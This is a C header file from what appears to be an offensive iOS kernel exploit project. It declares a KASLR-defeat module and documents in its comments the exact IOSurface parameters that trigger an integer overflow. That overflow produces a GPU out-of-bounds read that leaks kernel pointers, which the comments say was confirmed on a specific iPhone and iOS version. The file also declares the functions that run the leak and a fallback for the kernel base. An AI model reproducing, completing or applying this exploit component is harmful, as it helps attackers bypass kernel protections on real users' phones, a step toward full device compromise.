#pragma once
#include <stdint.h>

// GPU_KPTR — KASLR defeat via F1OOB cross-object OOB read.
//
// Mechanism (from iOS-Research, confirmed on iPhone17,2 / iOS 27.0.1):
//   IOSurface with compressionType=4 triggers an integer overflow in slice
//   allocation: sliceCount=4, dataPerSlice=0x4000, headerPerSlice=0x40000000.
//   Overflow: (0x4000+0x40000000)×4 = 0x100010000 → uint32 truncation = 0x10000.
//   Result: 64KB allocation with GPU access to adjacent objects.
//   Cross-object OOB read leaks kernel pointers from adjacent GPU metadata.
//
// Status: slide=0 confirmed on iPhone17,2. Needs device testing on iPhone16e.

typedef struct {
    uint64_t kernel_base;        // recovered kernel base (0 if failed)
    uint64_t slide;              // KASLR slide value
    int      oob_pages_scanned;  // how many pages we scanned OOB
    int      kptrs_found;        // kernel pointer count in OOB region
    int      status;             // 0=success, negative=error
    char     agx_class[64];      // AGX accelerator class name
    char     detail[256];        // human-readable status
} gpu_kptr_result_t;

// Run the F1OOB KASLR defeat. Allocates IOSurface with compressionType=4,
// creates a Metal compute pass to read OOB, scans for kernel pointers.
// Returns 0 on success, negative on failure.
int gpu_kptr_run(gpu_kptr_result_t *out);

// Get the unslid kernel base from the on-disk kernelcache (__TEXT_EXEC vmaddr).
// This is a fallback when GPU OOB finds no kptrs (slide=0 case).
// Wraps isurf_prim_kaslr_kbase_unslid() from the existing codebase.
uint64_t gpu_kptr_kbase_from_cache(void);

// Install log callback (routes through nj_log / notification system).
void gpu_kptr_set_logfn(void (*fn)(const char *s));
